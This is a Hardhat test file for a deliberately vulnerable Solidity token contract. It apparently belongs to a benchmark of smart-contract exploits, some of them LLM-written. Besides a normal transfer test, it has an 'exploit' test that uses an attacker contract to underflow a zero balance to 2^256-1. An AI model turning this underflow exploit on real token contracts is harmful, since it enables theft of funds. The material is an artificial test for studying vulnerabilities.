const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

function loadFromFile(contractName) {
  const json = JSON.parse(
    fs.readFileSync(
      path.join(
        __dirname,
        `../../artifacts/contracts/dataset/arithmetic/token.sol/${contractName}.json`
      )
    )
  );
  return { abi: json.abi, bytecode: json.bytecode };
}

describe("Token arithmetic (integer underflow)", function () {
  const INITIAL_SUPPLY = 1000n;

  async function deployToken() {
    const { abi, bytecode } = loadFromFile("Token");
    const F = await ethers.getContractFactory(abi, bytecode);
    const token = await F.deploy(INITIAL_SUPPLY);
    await token.waitForDeployment();
    return token;
  }

  it("functional check", async function () {
    const [deployer, user] = await ethers.getSigners();
    const token = await deployToken();

    // Deployer owns the whole initial supply.
    expect(await token.balanceOf(deployer.address)).to.equal(INITIAL_SUPPLY);

    // Honest transfer of part of the balance to another user.
    const amount = 250n;
    const tx = await token.connect(deployer).transfer(user.address, amount);
    await tx.wait();

    expect(await token.balanceOf(deployer.address)).to.equal(
      INITIAL_SUPPLY - amount
    );
    expect(await token.balanceOf(user.address)).to.equal(amount);

    // User can forward some of it on without reverting.
    const tx2 = await token.connect(user).transfer(deployer.address, 50n);
    await tx2.wait();

    expect(await token.balanceOf(user.address)).to.equal(amount - 50n);
    expect(await token.balanceOf(deployer.address)).to.equal(
      INITIAL_SUPPLY - amount + 50n
    );
  });

  it("exploit", async function () {
    const [deployer, victim] = await ethers.getSigners();
    const token = await deployToken();

    // Deploy the attacker contract; it holds 0 tokens.
    const AttackF = await ethers.getContractFactory(
      "contracts/llm/token_attack.sol:TokenAttack"
    );
    const attacker = await AttackF.deploy(await token.getAddress());
    await attacker.waitForDeployment();

    // Precondition: attacker truly owns nothing.
    expect(await attacker.myBalance()).to.equal(0n);

    // Exploit: transferring any positive amount from a zero balance
    // underflows the attacker's balance to a gigantic number.
    const tx = await attacker.connect(deployer).attack(victim.address, 1n);
    await tx.wait();

    const attackerBalance = await attacker.myBalance();

    // The attacker, who started with nothing, now holds a colossal balance.
    expect(attackerBalance).to.be.greaterThan(INITIAL_SUPPLY);
    // Sanity: it is the underflow value (2^256 - 1).
    expect(attackerBalance).to.equal((1n << 256n) - 1n);
  });
});
